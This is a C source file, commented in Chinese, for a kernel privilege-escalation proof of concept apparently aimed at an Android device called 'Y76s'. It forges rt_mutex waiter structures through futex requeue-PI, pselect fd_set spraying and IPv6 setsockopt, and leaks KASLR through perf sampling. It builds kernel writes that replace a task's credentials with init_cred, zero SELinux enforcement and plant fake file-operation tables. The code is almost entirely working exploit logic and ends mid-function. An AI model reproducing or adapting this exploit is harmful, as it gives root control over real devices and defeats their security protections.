/* y76_poc.c — Y76s 端到端 PoC
 * 流程：KernelSnitch(0x380) → base=mm&~0x7fff → skb 喷溅 payload
 *      → EDEADLK → waiter 用 pselect 写 W 的 6 个字段 → sched_setattr 触发
 * 判据：链干净返回 ⇒ 设备不崩；payload 未落地 / 映射错 ⇒ 崩
 * 布局（Y76s）：W = bits+0x30 ⇒ W+0 = global word 6, W+0x38 = word 13
 */
#define _GNU_SOURCE
#include <stdio.h>
#include <string.h>
#include <unistd.h>
#include <errno.h>
#include <stdint.h>
#include <stdlib.h>
#include <sched.h>
#include <pthread.h>
#include <sys/mman.h>
#include <sys/socket.h>
#include <sys/syscall.h>
#include <sys/un.h>
#include <sys/uio.h>
#include <sys/select.h>
#include <sys/resource.h>
#include <sys/time.h>
#include <fcntl.h>
#include <signal.h>
#include <sys/wait.h>
#include <dirent.h>
#include <netinet/in.h>
#include <linux/futex.h>
#include <time.h>
#include "kernelsnitch/kernelsnitch.h"

#define NFDS        320
#define LOCK_OFF    0xef0
#define W0_OFF      0x2220
#define SKB_SEND    (32*1024*2)

static volatile uint32_t *f_target,*f_wait,*f_chain;

/* ===== perf 采样：算 waiter 线程的 stack_base，进而得到 W ===== */
#include <linux/perf_event.h>

/* ===== ipv6 greqs 载体（参考 4.14-GhostLock-Root 的 G3 stamp） =====
 * setsockopt(AF_INET6, IPPROTO_IPV6, 46=MCAST_JOIN_SOURCE_GROUP, buf, 264)
 * do_ipv6_setsockopt 把 264 字节拷到自己的栈帧 SP+0x30
 *   greqs = E - 0x270,  W = E - 0x1E0 = greqs + 0x90
 * 我们只关心"拷贝落点"，用 family=0 让它返回 -EADDRNOTAVAIL
 */
static int g_greqs_sock = -1;

static int greqs_setup(void) {
  g_greqs_sock = socket(AF_INET6, SOCK_DGRAM, 0);
  return g_greqs_sock;
}

/* 把 264 字节 payload 塞进 group_source_req 并通过 setsockopt 落到内核栈 */
static int greqs_stamp(const unsigned char *stamp264) {
  if (g_greqs_sock < 0) return -1;
  errno = 0;
  int rc = setsockopt(g_greqs_sock, IPPROTO_IPV6, 46 /* MCAST_JOIN_SOURCE_GROUP */,
                      stamp264, (socklen_t)264);
  /* 期望返回 -1 且 errno == EADDRNOTAVAIL */
  return (rc == 0) ? 0 : -errno;
}

#define HW_PAGES 64   /* perf ring 数据区页数（256KB） */
static uint64_t g_ips[512]; static int g_nips = 0;
static uint64_t g_sel = 0;
static uint64_t g_dwin = 0;    /* scratch 线程的窗口：dummy + fake_lock 备选 */
static volatile int g_stage = 0;
static uint64_t g_cwin = 0, g_bwin = 0;
static uint64_t g_sel_slide = 0;
static uint64_t g_uhid_slot = 0;
static uint64_t g_bootid_data = 0;   /* boot_id ctl_table.data 字段地址（+slide）*/
static uint64_t g_read_target = 0;
static uint64_t g_init_task = 0;
static int g_use_mm = 0;
static char **g_argv_g = 0;     /* 供 execv 重启自身 */
static uint64_t g_cred_target = 0;  /* KS_CRED: 要覆盖 cred 的 task+0x638 */   /* main 已用 mm 设定读目标，waiter 不要覆盖 */    /* init_task 运行时地址（静态+slide）*/   /* 想读的内核地址 */   /* uhid miscdevice.fops 槽（+slide）*/
static long g_K = 0;          /* raw SP → bits 的常数偏移（由 waiter 标定）*/
static pthread_mutex_t g_pm = PTHREAD_MUTEX_INITIALIZER;
static int g_scpipe[2] = {-1,-1};
static uint64_t g_misclist = 0;
static uint64_t g_child = 0;   /* .bss 地址：byte1=0 ⇒ enforcing=0；[+0x10]=0 ⇒ rb_next 不乱走 */   /* ★ selinux_state.enforcing 运行时地址 */
static uint32_t g_minor = 0;       /* 伪造的 minor 号 */
static int g_perf_fd = -1;
static void *g_perf_ring = MAP_FAILED;
static volatile struct perf_event_mmap_page *g_perf_mp;
static unsigned char *g_perf_base;
static uint64_t g_perf_mask;
static uint64_t g_perf_tail;

static int perf_setup(int tid) {
  struct perf_event_attr a;
  int pgsz;
  memset(&a, 0, sizeof a);
  a.size = sizeof a;
  a.type = PERF_TYPE_SOFTWARE;
  a.config = PERF_COUNT_SW_CPU_CLOCK;
  a.sample_period = 10000;
  a.sample_type = PERF_SAMPLE_IP | PERF_SAMPLE_TID | PERF_SAMPLE_REGS_INTR;
  a.sample_regs_intr = (1ULL << 31) | (1ULL << 32);
  a.exclude_kernel = 0;
  a.watermark = 1;
  a.wakeup_watermark = 1;
  g_perf_fd = (int)syscall(__NR_perf_event_open, &a, (pid_t)tid, -1, -1, 0);
  if (g_perf_fd < 0) return -1;
  pgsz = (int)sysconf(_SC_PAGESIZE);
  g_perf_ring = mmap(NULL, (size_t)(1+HW_PAGES)*pgsz, PROT_READ|PROT_WRITE, MAP_SHARED, g_perf_fd, 0);
  if (g_perf_ring == MAP_FAILED) return -1;
  g_perf_mp = (volatile struct perf_event_mmap_page *)g_perf_ring;
  g_perf_base = (unsigned char *)g_perf_ring + pgsz;
  g_perf_mask = (uint64_t)(HW_PAGES*pgsz - 1);
  g_perf_tail = 0;
  return 0;
}

/* 从 ring 里找 waiter_tid 的内核样本，返回 stack_base；失败返回 0 */
static __attribute__((noinline)) void gl_spin_futex(void) {
  int fw = 0x1234;
  for (int k = 0; k < 30000; k++)
    syscall(SYS_futex, &fw, 0, 0x9999, NULL, NULL, 0);
}

static uint64_t perf_stack_base(int tid) {
  uint64_t head;
  int rounds;
  int pgsz = (int)sysconf(_SC_PAGESIZE);
  int self_pid = (int)getpid();
  int dbg_total = 0, dbg_kern = 0;
  (void)pgsz;
  uint32_t dbg_tids[8]; int dbg_cnt[8]; int dbg_nt = 0;
  int found = 0; uint64_t found_sp = 0;
  if (g_perf_fd < 0) return 0;
  for (rounds = 0; rounds < 4000; rounds++) {
    uint64_t off, first;
    unsigned char rec[64];
    struct { uint32_t type; uint16_t misc; uint16_t size; } h;
    uint64_t ip, tidw, abi, sp;
    if ((rounds & 15) != 0) { continue; }
    __sync_synchronize();
    head = g_perf_mp->data_head;
    __sync_synchronize();
    while (g_perf_tail != head) {
      off = g_perf_tail & g_perf_mask;
      first = (uint64_t)(HW_PAGES*pgsz) - off;
      if (first > sizeof(rec)) first = sizeof(rec);
      memcpy(rec, g_perf_base + off, first);
      if (first < sizeof(rec)) memcpy(rec + first, g_perf_base, sizeof(rec) - first);
      memcpy(&h, rec, sizeof h);
      if (h.size < 8 || h.size > sizeof(rec)) break;
      if (h.type == PERF_RECORD_SAMPLE && h.size >= 48) {
        memcpy(&ip,  rec + 8, 8);
        memcpy(&tidw, rec + 16, 8);
        memcpy(&abi, rec + 24, 8);
        memcpy(&sp,  rec + 32, 8);
        /* tidw = (tid << 32) | pid —— 与参考一致 */
        if (abi == 2) {
          uint32_t lo = (uint32_t)(tidw & 0xFFFFFFFFu);
          int q;
          dbg_kern++;
          if (g_nips < 512 && sp >= 0xFFFFFF8000000000ULL) g_ips[g_nips++] = ip;
          for (q = 0; q < dbg_nt; q++) if (dbg_tids[q] == lo) { dbg_cnt[q]++; break; }
          if (q == dbg_nt && dbg_nt < 8) { dbg_tids[dbg_nt] = lo; dbg_cnt[dbg_nt] = 1; dbg_nt++; }
        }
        dbg_total++;
        if (abi == 2 && sp >= 0xFFFFFF8000000000ULL &&
            (uint32_t)(tidw & 0xFFFFFFFFu) == (uint32_t)self_pid &&
            (uint32_t)(tidw >> 32) == (uint32_t)tid) {
          if (!found_sp) found_sp = sp;              /* 第一个样本的 SP */
          if (g_nips < 512) g_ips[g_nips++] = ip;    /* ★ 收集所有 IP */
          found = 1;
        }
      }
      g_perf_tail += h.size;
      g_perf_mp->data_tail = g_perf_tail;
    }
  }
  { int q;
    printf("PERFDBG pid=%d want_tid=%d total=%d kern=%d n_tids=%d\n",
           self_pid, tid, dbg_total, dbg_kern, dbg_nt);
    for (q = 0; q < dbg_nt; q++)
      printf("PERFDBG   tid=%u count=%d\n", dbg_tids[q], dbg_cnt[q]);
    fflush(stdout);
  }
  return found ? (found_sp & ~0x3FFFULL) : 0;
}
static uint64_t perf_raw_sp(int tid) {
  uint64_t head;
  int rounds;
  int pgsz = (int)sysconf(_SC_PAGESIZE);
  int self_pid = (int)getpid();
  int dbg_total = 0, dbg_kern = 0;
  (void)pgsz;
  uint32_t dbg_tids[8]; int dbg_cnt[8]; int dbg_nt = 0;
  int found = 0; uint64_t found_sp = 0;
  if (g_perf_fd < 0) return 0;
  for (rounds = 0; rounds < 4000; rounds++) {
    uint64_t off, first;
    unsigned char rec[64];
    struct { uint32_t type; uint16_t misc; uint16_t size; } h;
    uint64_t ip, tidw, abi, sp;
    if ((rounds & 15) != 0) { continue; }
    __sync_synchronize();
    head = g_perf_mp->data_head;
    __sync_synchronize();
    while (g_perf_tail != head) {
      off = g_perf_tail & g_perf_mask;
      first = (uint64_t)(HW_PAGES*pgsz) - off;
      if (first > sizeof(rec)) first = sizeof(rec);
      memcpy(rec, g_perf_base + off, first);
      if (first < sizeof(rec)) memcpy(rec + first, g_perf_base, sizeof(rec) - first);
      memcpy(&h, rec, sizeof h);
      if (h.size < 8 || h.size > sizeof(rec)) break;
      if (h.type == PERF_RECORD_SAMPLE && h.size >= 48) {
        memcpy(&ip,  rec + 8, 8);
        memcpy(&tidw, rec + 16, 8);
        memcpy(&abi, rec + 24, 8);
        memcpy(&sp,  rec + 32, 8);
        /* tidw = (tid << 32) | pid —— 与参考一致 */
        if (abi == 2) {
          uint32_t lo = (uint32_t)(tidw & 0xFFFFFFFFu);
          int q;
          dbg_kern++;
          if (g_nips < 512 && sp >= 0xFFFFFF8000000000ULL) g_ips[g_nips++] = ip;
          for (q = 0; q < dbg_nt; q++) if (dbg_tids[q] == lo) { dbg_cnt[q]++; break; }
          if (q == dbg_nt && dbg_nt < 8) { dbg_tids[dbg_nt] = lo; dbg_cnt[dbg_nt] = 1; dbg_nt++; }
        }
        dbg_total++;
        if (abi == 2 && sp >= 0xFFFFFF8000000000ULL &&
            (uint32_t)(tidw & 0xFFFFFFFFu) == (uint32_t)self_pid &&
            (uint32_t)(tidw >> 32) == (uint32_t)tid) {
          if (!found_sp) found_sp = sp;              /* 第一个样本的 SP */
          if (g_nips < 512) g_ips[g_nips++] = ip;    /* ★ 收集所有 IP */
          found = 1;
        }
      }
      g_perf_tail += h.size;
      g_perf_mp->data_tail = g_perf_tail;
    }
  }
  { int q;
    printf("PERFDBG pid=%d want_tid=%d total=%d kern=%d n_tids=%d\n",
           self_pid, tid, dbg_total, dbg_kern, dbg_nt);
    for (q = 0; q < dbg_nt; q++)
      printf("PERFDBG   tid=%u count=%d\n", dbg_tids[q], dbg_cnt[q]);
    fflush(stdout);
  }
  return found ? found_sp : 0;
}

static uint64_t g_W = 0;   /* perf 测出的 rt_mutex_waiter 绝对地址 */
static int g_bitshift = 0;   /* 补偿 bits 与 W-0x30 的偏差（word 计） */
static volatile int waiter_ready, owner_started, waiter_waiting, done_edeadlk, waiter_tid, owner_tid, forged, armed, waiter_sampled;
static volatile int owner_chain_done = 0;   /* ★ 参照 Y7s：owner 拿到 chain 后置 1 */
static int g_timeout_ms = 30000;
static int g_delay_us  = 0;
static uint64_t base, fake_lock, fake_w0;
static int sv[2];

static long fop(volatile uint32_t *u,int op,uint32_t val,void*to,void*u2,uint32_t v3){
  return syscall(SYS_futex,u,op,val,to,u2,v3);
}
struct sched_attr_k { uint32_t size, sched_policy; uint64_t sched_flags; int32_t sched_nice; uint32_t sched_priority; uint64_t r,d,p; };

static void put_gword(fd_set *in, fd_set *out, fd_set *ex, int w, uint64_t value){
  int base_bit = w*64, set = base_bit/NFDS, bit = base_bit%NFDS;
  for (int i=0;i<64;i++){
    if (!((value>>i)&1ULL)) continue;
    int b=bit+i; if (b>=NFDS) break;
    if (set==0) FD_SET(b,in); else if (set==1) FD_SET(b,out); else FD_SET(b,ex);
  }
}

static __attribute__((noinline)) void gl_do_pselect(fd_set *in, fd_set *out, fd_set *ex) {
  syscall(SYS_pselect6, NFDS, in, out, ex, NULL, NULL);
}

#ifndef MMSZ
#define MMSZ 0x380
#endif
static int g_word = 9;
static int g_lo = 0, g_hi = 14;
static int g_pipe[2] = {-1,-1};

static void perf_close(void) {
  if (g_perf_ring && g_perf_ring != MAP_FAILED) {
    munmap(g_perf_ring, (size_t)(1+HW_PAGES)*4096); g_perf_ring = MAP_FAILED;
  }
  if (g_perf_fd >= 0) { close(g_perf_fd); g_perf_fd = -1; }
  g_perf_mp = NULL; g_perf_base = NULL;
}

/* ===== 最小 scratch 线程：只提供 dummy waiter ===== */
struct sc_min { volatile int tid; volatile int cmd; volatile uint64_t win; volatile int ready; };
static struct sc_min g_scm;
static uint64_t g_perf_mtx_dummy;

static void park_min(void) {
  fd_set in,out,ex; FD_ZERO(&in);FD_ZERO(&out);FD_ZERO(&ex);
  uint64_t cb = 0, T = 0, R = 0, PC = 0;
  (void)cb;(void)T;(void)R;(void)PC;
  { uint64_t w[15]; memset(w,0,sizeof w);
    w[1] = g_dwin + 0x20;   /* rb_node     = dummy */
    w[2] = g_dwin + 0x20;   /* rb_leftmost = dummy */
    w[4] = 1;               /* dummy.parent_color */
    w[11]= g_dwin + 0x00;   /* dummy.lock  = fake_lock */
    for (int i=0;i<15;i++) if (w[i]) put_gword(&in,&out,&ex,i,w[i]);
  }
  int hiw = fcntl(0, F_DUPFD, NFDS + 32);
  if (hiw >= 0) {
    for (int fd = 3; fd < NFDS; fd++)
      if (FD_ISSET(fd,&in)||FD_ISSET(fd,&out)||FD_ISSET(fd,&ex)) dup2(g_pipe[0], fd);
    close(hiw);
  }
  int rfd = dup2(g_pipe[0], NFDS - 1);
  if (rfd >= 0) FD_SET(NFDS - 1, &ex);
  gl_do_pselect(&in,&out,&ex);
}

static void *scratch_min(void *x) {
  (void)x;
  g_scm.tid = (int)syscall(SYS_gettid);
  g_scm.ready = 1;
  while (g_scm.cmd != 1) usleep(1000);
  gl_spin_futex();
  g_scm.cmd = 3;
  while (g_scm.cmd != 2) usleep(1000);
  park_min();
  return NULL;
}


struct sc2 { volatile int tid, cmd, ready; volatile uint64_t win; int which; };
static struct sc2 g_sB = {0,0,0,0,1}, g_sC = {0,0,0,0,2};

static void park_sc2(uint64_t win, int which) {
  fd_set in,out,ex; FD_ZERO(&in);FD_ZERO(&out);FD_ZERO(&ex);
  uint64_t cb=0,T=0,R=0,PC=0; (void)cb;(void)T;(void)R;(void)PC;
  uint64_t w[15]; memset(w,0,sizeof w);
  if (which == 1) {
    /* B：fops 表（read=0 以满足 *(R+0x10)==0）*/
    w[ 3] = 0xffffff800851da94ULL + g_sel_slide;   /* write = configfs_write_file */
    w[ 9] = 0xffffff8008fb4d50ULL + g_sel_slide;   /* ioctl = ashmem_ioctl */
    w[12] = 0xffffff8008fb55e8ULL + g_sel_slide;   /* open  = ashmem_open */
  } else {
    /* C：miscdevice 外壳（fops 先留 0）*/
    w[ 0] = 127;                 /* minor */
    w[ 2] = 0;                   /* fops = 0 */
    w[ 3] = g_misclist;          /* list.next = &misc_list */
  }
  for (int i=0;i<15;i++) if (w[i]) put_gword(&in,&out,&ex,i,w[i]);
  int hiw = fcntl(0, F_DUPFD, NFDS + 32);
  if (hiw >= 0) {
    for (int fd = 3; fd < NFDS; fd++)
      if (FD_ISSET(fd,&in)||FD_ISSET(fd,&out)||FD_ISSET(fd,&ex)) dup2(g_scpipe[0], fd);
    close(hiw);
  }
  int rfd = dup2(g_scpipe[0], NFDS - 1);
  if (rfd >= 0) FD_SET(NFDS - 1, &ex);
  gl_do_pselect(&in,&out,&ex);
}

static void *scratch_sc2(void *x) {
  struct sc2 *a = (struct sc2 *)x;
  a->tid = (int)syscall(SYS_gettid); a->ready = 1;
  while (a->cmd != 1) usleep(1000);
  gl_spin_futex();
  a->cmd = 3;
  while (a->cmd != 2) usleep(1000);
  park_sc2(a->win, a->which);
  return NULL;
}

static void pselect_forge(void){
  fd_set in,out,ex; FD_ZERO(&in);FD_ZERO(&out);FD_ZERO(&ex);
  printf("FORGE ENTER stage=%d ZERO=%s CRED=%s W2=%s\n", g_stage,
         getenv("KS_ZERO")?getenv("KS_ZERO"):"-",
         getenv("KS_CRED")?getenv("KS_CRED"):"-",
         getenv("KS_W2")?getenv("KS_W2"):"-"); fflush(stdout);
  uint64_t cb = g_W - 0x30;
  uint64_t T = cb, R = cb + 0x90, PC = g_sel - 8;
  (void)T;(void)R;
  if (g_stage == 0) {
    /* 阶段 0：*(uhid_fops_slot) = 窗口+0x10 */
    put_gword(&in,&out,&ex,  0+g_bitshift, 0);            /* wait_lock */
    put_gword(&in,&out,&ex,  1+g_bitshift, 0);            /* rb_node */
    put_gword(&in,&out,&ex,  2+g_bitshift, g_W);          /* rb_leftmost = W */
    put_gword(&in,&out,&ex,  3+g_bitshift, 0);            /* owner */
    { const char *zr = getenv("KS_ZERO");
      if (zr) {
        /* ★ 干净地写 0：目标必须可写；R=0 ⇒ 无第二次写 ✓ */
        uint64_t t = strtoull(zr, 0, 0) + g_sel_slide;
        put_gword(&in,&out,&ex,  6+g_bitshift, t - 8);
        put_gword(&in,&out,&ex,  7+g_bitshift, 0);
        put_gword(&in,&out,&ex,  8+g_bitshift, 0);        /* rb_left */
        put_gword(&in,&out,&ex, 12+g_bitshift, 0);        /* task = 0 ⇒ child=0 时不会 wake */
        put_gword(&in,&out,&ex, 13+g_bitshift, cb);       /* W.lock = fake_lock */
        put_gword(&in,&out,&ex, 14+g_bitshift, 130);      /* prio */
        printf("ZERO mode: *(%#llx) = 0\n", (unsigned long long)t); fflush(stdout);
      } else { const char *cr = getenv("KS_CRED");
      if (cr) {
        /* ★ 标准写：*(task+0x638) = init_cred */
        g_cred_target = strtoull(cr, 0, 0);
        put_gword(&in,&out,&ex,  6+g_bitshift, g_cred_target - 8);
        put_gword(&in,&out,&ex,  7+g_bitshift, 0xffffff800a4dbcb8ULL + g_sel_slide);
        printf("CRED mode: *(\%#llx) = init_cred\n", (unsigned long long)g_cred_target); fflush(stdout);
      } else { const char *w2 = getenv("KS_W2");
      if (w2) {
        /* ★ 用链的【第二次写】：A = target+8，R = boot_id_data
           ⇒ *(boot_id_data) = A - 8 = target  ⇒ data = target
           约束 *(R+0x10) = *(table+0x18) = 0 ✓ */
        put_gword(&in,&out,&ex,  6+g_bitshift, g_read_target);   /* parent_color = target ⇒ A = target+8 */
        put_gword(&in,&out,&ex,  7+g_bitshift, g_bootid_data);   /* R = boot_id_data */
        printf("W2 mode: target=%#llx\n",(unsigned long long)g_read_target); fflush(stdout);
      } else {
        put_gword(&in,&out,&ex,  6+g_bitshift, g_bootid_data - 8);
        put_gword(&in,&out,&ex,  7+g_bitshift, g_read_target);
      } } } }
    put_gword(&in,&out,&ex,  8+g_bitshift, 0);            /* rb_left */
    put_gword(&in,&out,&ex, 12+g_bitshift, 0);            /* task */
    /* ★★★ 关键修复：w13/w14 必须在所有写模式下都设置
       否则 rt_mutex_adjust_prio_chain+0x14c 崩（KS_CRED 一直因此失败）*/
    put_gword(&in,&out,&ex, 13+g_bitshift, cb);           /* W.lock = fake_lock */
    put_gword(&in,&out,&ex, 14+g_bitshift, 130);          /* prio */
    put_gword(&in,&out,&ex, 13+g_bitshift, cb);           /* W.lock = fake_lock */
    put_gword(&in,&out,&ex, 14+g_bitshift, 130);          /* prio */
    printf("STAGE0 uhid_slot=%#llx R=%#llx\n",
           (unsigned long long)g_uhid_slot, (unsigned long long)(cb+0x10)); fflush(stdout);
  } else {
    /* 阶段 1：把窗口+0x10 处填成假 fops（不触发链）*/
    { const char *ch = getenv("KS_CHAIN");
      if (ch) {
        /* 阶段 1：写 *(boot_id_data) = init_task+0x508 */
        put_gword(&in,&out,&ex,  0+g_bitshift, 0);
        put_gword(&in,&out,&ex,  1+g_bitshift, 0);
        put_gword(&in,&out,&ex,  2+g_bitshift, g_W);
        put_gword(&in,&out,&ex,  3+g_bitshift, 0);
        { const char *mk1 = getenv("KS_CH1MARK");
          put_gword(&in,&out,&ex,  6+g_bitshift,
                    mk1 ? 0xdeadbeefdeadbeefULL : (g_bootid_data - 8));
          put_gword(&in,&out,&ex,  7+g_bitshift,
                    mk1 ? 0xdeadbeefdeadbeefULL : (g_init_task + 0x508)); }
        put_gword(&in,&out,&ex,  8+g_bitshift, 0);
        put_gword(&in,&out,&ex, 12+g_bitshift, 0);
        put_gword(&in,&out,&ex, 13+g_bitshift, cb);
        put_gword(&in,&out,&ex, 14+g_bitshift, 130);
        printf("CHAIN stage1: *(boot_id.data)=%#llx\n", (unsigned long long)(g_init_task+0x508)); fflush(stdout);
      } }
    if (!getenv("KS_CHAIN")) {
      put_gword(&in,&out,&ex,  2+g_bitshift, 0);   /* fops.owner = 0 */
      put_gword(&in,&out,&ex,  4+g_bitshift, 0xffffff800851d8acULL + g_sel_slide);
      put_gword(&in,&out,&ex,  5+g_bitshift, 0xffffff800851da94ULL + g_sel_slide);
      put_gword(&in,&out,&ex, 11+g_bitshift, 0xffffff8008fb4d50ULL + g_sel_slide);
      { const char *no = getenv("KS_NOOPEN");
        put_gword(&in,&out,&ex, 14+g_bitshift,
                  no ? 0ULL : (0xffffff8008fb55e8ULL + g_sel_slide)); }
      printf("STAGE1 fops 填入窗口+0x10\n"); fflush(stdout);
    }
  }
  (void)PC;
  int hiw = fcntl(0, F_DUPFD, NFDS + 32);
  if (hiw >= 0) {
    for (int fd = 3; fd < NFDS; fd++)
      if (FD_ISSET(fd,&in)||FD_ISSET(fd,&out)||FD_ISSET(fd,&ex)) dup2(g_pipe[0], fd);
    close(hiw);
  }
  int rfd = dup2(g_pipe[0], NFDS - 1);
  if (rfd >= 0) FD_SET(NFDS - 1, &ex);
  armed = 1;
  gl_do_pselect(&in,&out,&ex);
}

/* ★ greqs 载体版的 forge：264 字节，fake_lock=greqs+0, waiter=greqs+0x90 */
static void greqs_forge(void) {
  static unsigned char st[264];
  uint64_t fl, wt;
  memset(st, 0, sizeof st);
  /* 先用 g_W 反推 greqs 基址：greqs = W - 0x90 */
  fl = g_W - 0x90;                 /* fake_lock */
  wt = g_W;                        /* waiter */
  *(uint64_t*)(st + 0x00) = 0;             /* fake_lock.wait_lock */
  *(uint64_t*)(st + 0x08) = wt;            /* fake_lock.rb_root = W */
  *(uint64_t*)(st + 0x10) = wt;            /* fake_lock.rb_leftmost = W */
  *(uint64_t*)(st + 0x18) = 0;             /* fake_lock.owner */
  *(uint64_t*)(st + 0x90 + 0x00) = 0;      /* waiter.tree.__rb_parent_color */
  *(uint64_t*)(st + 0x90 + 0x08) = 0;      /* waiter.tree.rb_right */
  *(uint64_t*)(st + 0x90 + 0x10) = 0;      /* waiter.tree.rb_left */
  *(uint64_t*)(st + 0x90 + 0x18) = 0;      /* waiter.pi_tree */
  *(uint64_t*)(st + 0x90 + 0x20) = 0;
  *(uint64_t*)(st + 0x90 + 0x28) = 0;
  *(uint64_t*)(st + 0x90 + 0x30) = 0;      /* waiter.task */
  *(uint64_t*)(st + 0x90 + 0x38) = fl;     /* waiter.lock = fake_lock */
  *(uint64_t*)(st + 0x90 + 0x40) = 120;    /* waiter.prio */
  {
    int r = greqs_stamp(st);
    printf("GREQS stamp fl=%#llx w=%#llx rc=%d\n",
           (unsigned long long)fl, (unsigned long long)wt, r);
    fflush(stdout);
  }
}


/* 用收集到的 IP 匹配已知静态函数，求 KASLR slide */
static uint64_t perf_compute_slide(void) {
  static const struct { uint64_t addr; uint64_t span; } kn[] = {
    { 0xffffff800955cd78ULL, 0x60  },  /* _raw_spin_trylock */
    { 0xffffff8008221eb4ULL, 0x200 },  /* mm_init */
    { 0xffffff8008321a8cULL, 0x300 },  /* do_futex */
    { 0xffffff8008484fc4ULL, 0x300 },  /* core_sys_select */
    { 0xffffff80082c3208ULL, 0x800 },  /* rt_mutex_adjust_prio_chain */
    { 0xffffff8008327304ULL, 0x300 },  /* futex_wait_queue_me */
    { 0xffffff8008323960ULL, 0x140 },  /* futex_wait */
    { 0xffffff8008485c34ULL, 0x100 },  /* SyS_pselect6 */
    { 0xffffff80083260d0ULL, 0x100 },  /* SyS_futex */
    { 0xffffff8008409970ULL, 0x200 },  /* vm_mmap_pgoff */
  };
  const int nk = (int)(sizeof(kn)/sizeof(kn[0]));
  uint64_t best = 0; int best_hits = 0; uint64_t s; int i, k;
  if (!g_nips) return 0;
  for (s = 0; s < 0x4000000000ULL; s += 0x200000ULL) {
    int hits = 0;
    for (i = 0; i < g_nips; i++) {
      for (k = 0; k < nk; k++) {
        uint64_t lo = kn[k].addr + s;
        if (g_ips[i] >= lo && g_ips[i] < lo + kn[k].span) { hits++; break; }
      }
    }
    if (hits > best_hits) { best_hits = hits; best = s; }
  }
  /* ★ 改进：记录前 3 名候选并打印，加置信度门槛 */
  { uint64_t c1=0,c2=0,c3=0; int h1=0,h2=0,h3=0;
    for (s = 0; s < 0x4000000000ULL; s += 0x200000ULL) {
      int hits = 0;
      for (i = 0; i < g_nips; i++) {
        for (k = 0; k < nk; k++) {
          uint64_t lo = kn[k].addr + s;
          if (g_ips[i] >= lo && g_ips[i] < lo + kn[k].span) { hits++; break; }
        }
      }
      if (hits > h1) { c3=c2;h3=h2; c2=c1;h2=h1; c1=s;h1=hits; }
      else if (hits > h2) { c3=c2;h3=h2; c2=s;h2=hits; }
      else if (hits > h3) { c3=s;h3=hits; }
    }
    printf("PERF top1=%#llx/%d  top2=%#llx/%d  top3=%#llx/%d  (nips=%d)\n",
           (unsigned long long)c1,h1,(unsigned long long)c2,h2,
           (unsigned long long)c3,h3,g_nips); fflush(stdout);
    /* ★★★ 参照 Y7s perf_kaslr_probe：用 min_ip 做独立判据交叉验证
       slide_minip = ((min_ip & ~0x1FFFFF) + 0x80000) - KIMAGE_TEXT_BASE */
    { uint64_t min_ip = ~0ULL; int kn_ = 0;
      for (i = 0; i < g_nips; i++)
        if ((g_ips[i] >> 48) == 0xffff) { if (g_ips[i] < min_ip) min_ip = g_ips[i]; kn_++; }
      if (kn_ > 0) {
        uint64_t block = min_ip & ~0x1FFFFFULL;
        uint64_t text  = block + 0x80000ULL;
        uint64_t slid  = text - 0xffffff8008080000ULL;
        printf("PERF min_ip=%#llx minip_slide=%#llx (2MB-aligned=%d) kn=%d\n",
               (unsigned long long)min_ip, (unsigned long long)slid,
               (int)((slid & 0x1FFFFFULL) == 0), kn_); fflush(stdout);
        if (h1 >= 8 && h1 >= 2*h2 && slid == c1) {
          printf("PERF slide=%#llx hits=%d/%d CONFIDENT(minip-agree)\n",
                 (unsigned long long)c1, h1, g_nips); fflush(stdout);
          return c1;
        }
        /* ★ 不在 exploit 内 gate：两候选不一致时仍返回符号匹配结果，
           由 wrapper 用锚点（init_task.comm=="swapper"）裁决 ✓ */
        printf("PERF SLIDE-DISAGREE (match=%#llx minip=%#llx) -> use match, wrapper must verify\n",
               (unsigned long long)c1, (unsigned long long)slid); fflush(stdout);
        if (c1) return c1;
        return slid;
      }
    }
    if (h1 >= 8 && h1 >= 2*h2) {
      printf("PERF slide=%#llx hits=%d/%d CONFIDENT\n",
             (unsigned long long)c1, h1, g_nips); fflush(stdout);
      return c1;
    }
    printf("PERF SLIDE-UNRELIABLE (h1=%d h2=%d)\n", h1, h2); fflush(stdout);
    return 0;
  }
}

static void *waiter_thread(void *x){
  (void)x;
  waiter_tid=gettid();
  fop(f_chain,FUTEX_LOCK_PI,0,NULL,NULL,0);
  waiter_ready=1;
  while(!owner_started) usleep(1000);
  struct timespec ts; clock_gettime(CLOCK_MONOTONIC,&ts); ts.tv_sec += g_timeout_ms/1000; ts.tv_nsec += (long)(g_timeout_ms%1000)*1000000L; if(ts.tv_nsec>=1000000000L){ts.tv_sec++;ts.tv_nsec-=1000000000L;}
  waiter_waiting=1;
  /* ★ 阻塞前产生一批内核样本，供 perf 采样 */
  /* ★ waiter 自己打开 perf（pid=0 表示"调用线程自己"），fd 在进程内共享 */
  if (perf_setup(0) != 0)
    printf("W: perf_setup(self) failed errno=%d\n", errno);
  else
    printf("W: perf attached to self tid=%d\n", waiter_tid);
  fflush(stdout);
  { int fw = 0x1234;
    for (int k = 0; k < 3000; k++)
      syscall(SYS_futex, &fw, 0 /*FUTEX_WAIT*/, 0x9999, NULL, NULL, 0); }
  waiter_sampled = 1;      /* ★ 告诉主线程：样本已产生，可以采样了 */
  printf("W: about to block (word=%d)\n", g_word); fflush(stdout);
  fop(f_wait,FUTEX_WAIT_REQUEUE_PI,0,&ts,(void*)f_target,0);
  /* ★ 绝不能在这里 printf：write() 的帧深会覆盖 W（W = X − 0x1e0） */
  while(!done_edeadlk){ for(volatile int i=0;i<20000;i++); }
  /* ★★★ 参照 Y7s main_y7s.c waiter_thread 的关键顺序：
     "detach FIRST (unlock chain so owner's LOCK_PI completes)"
     我们的 waiter 一直持有 f_chain ⇒ owner 的 LOCK_PI(f_chain) 永远不返回
     ⇒ 优先级链走不下去 ⇒ 链永不触发 ✗
     所以必须在进入 pselect 之前先 UNLOCK_PI(f_chain) ✓ */
  { int se = errno;
    long ur = fop(f_chain, FUTEX_UNLOCK_PI, 0, NULL, NULL, 0);
    printf("WAITER UNLOCK chain ret=%ld errno=%d\n", ur, errno); fflush(stdout);
    errno = se; }
  /* ★ 参照 Y7s waiter_thread：UNLOCK 之后必须等 owner 真正拿到 chain
     "detach FIRST ... THEN wait for owner_chain_done" */
  { int w=0; while(owner_chain_done == 0 && w < 5000){ usleep(1000); w++; }
    printf("WAITER wait owner_chain_done=%d (waited %dms)\n", owner_chain_done, w); fflush(stdout); }
  for (g_stage = 0; g_stage < 2; g_stage++) {
    pselect_forge();          /* 阻塞：main 往管道写 1 字节后返回 */
    forged = g_stage + 1;
    { int w=0; while (armed && w < 3000) { usleep(1000); w++; } }  /* 等 main 清 armed */
  }
  while(1){ for(volatile int i=0;i<20000;i++); }
  return NULL;
}
static void *owner_thread(void *x){
  (void)x;
  owner_tid=gettid();
